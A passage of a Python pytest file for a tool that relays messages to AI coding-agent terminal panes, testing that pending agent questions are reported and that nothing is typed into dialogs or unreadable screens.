    [text] = await two.asks("t2", recorded("question-multi"), state) + await two.passes(30)

    assert "2, Team, has a question" in text and "Which colours" in text
    await two.says(f"no {code_in([text])}")
    assert two.herdr.keys == [("pane-of-t2", "esc")]


async def test_a_dialog_that_appears_just_before_the_finish_message(two):
    await two.turns("t2", "idle")
    assert await two.passes(4) == []
    two.shows("t2", recorded("question-multi"))

    [text] = await two.passes(10)

    assert "has a question" in text


async def test_no_yes_while_herdr_does_not_say_that_it_waits(two):
    [text] = await two.asks("t2", SHORT, "done")
    await two.says(f"yes {code_in([text])}")

    assert NO_YES in text
    assert two.herdr.keys == []


async def test_a_question_behind_a_finish_is_told_when_the_screen_can_be_read_again(two):
    two.reply("t2", "All done")
    two.shows("t2", recorded("question-multi"))
    two.herdr.refuse_in["read_screen"] = HerdrError("scrolled up")
    assert len(await two.finish("t2")) == 1
    del two.herdr.refuse_in["read_screen"]

    [text] = await two.passes(16)

    assert "has a question" in text


async def test_an_agent_first_seen_with_a_dialog_is_told(two):
    two.agent("t3", "New", "unknown")
    two.shows("t3", recorded("question-single"))
    await two.connects()

    [text] = await two.passes(3)

    assert "3, New, has a question" in text


@pytest.mark.parametrize("state", ["idle", "done", "working", "unknown"])
@pytest.mark.parametrize("name", ["question-multi", "question-single", "bash-short", "bash-long", "web-fetch",
                                  "powershell-short", "narrow-bash", "narrow-edit"])
async def test_nothing_is_typed_into_a_dialog(two, state, name):
    two.agent("t2", "Team", state)
    two.shows("t2", recorded(name))

    [answer] = await two.says("2")
    assert answer == "Now on 2, Team (WAITING FOR YOU)."
    for text in ("2: hi", "hi"):
        [answer] = await two.says(text)
        assert "Not sent" in answer and '"show 2"' in answer
    await two.says("esc 2")

    assert two.herdr.prompts == two.herdr.keys == []


@pytest.mark.parametrize("screen", ["", "Do you trust this?\n [Enter]", INPUT_BOX.replace("❯", "! ls"),
                                    f"{RULE}\n❯\n{RULE}\n  ❯ 1. Sonnet\n    2. Opus"])
async def test_nothing_is_typed_without_the_input_line(two, screen):
    two.agent("t2", "Team", "working")
    two.shows("t2", screen)

    for text in ("2: hi", "esc 2"):
        [answer] = await two.says(text)
        assert "Not sent" in answer or "Not interrupted" in answer
    assert two.herdr.prompts == two.herdr.keys == []


async def test_nothing_is_typed_when_the_screen_cannot_be_read(two):
    two.herdr.refuse_in["read_screen"] = HerdrError("pipe D:\\broken")

    for text in ("2: hi", "esc 2"):
        [answer] = await two.says(text)
        assert answer.startswith("Not ") and "can't be read" in answer and "broken" not in answer
    assert two.herdr.prompts == two.herdr.keys == []


@pytest.mark.parametrize("name", ["idle", "list-in-reply", "working"])
async def test_a_screen_without_a_dialog_takes_a_prompt(two, name):
    # What stands in these input lines is a grey hint. They were recorded without colours.
    two.shows("t2", re.sub("(?m)^(❯\u00a0)(.+)$", "\\1\x1b[2m\\2\x1b[0m", recorded(name)))
    assert await two.says("2: hi") == ["Sent to 2, Team."]

    [text] = await two.finish("t2")
    assert "2, Team, finished" in text


async def test_another_kind_of_agent_takes_a_prompt(two):
    two.agent("t2", "Team", kind="codex")
    two.shows("t2", "› Ask Codex to do anything")

    assert await two.says("2: hi") == ["Sent to 2, Team."]
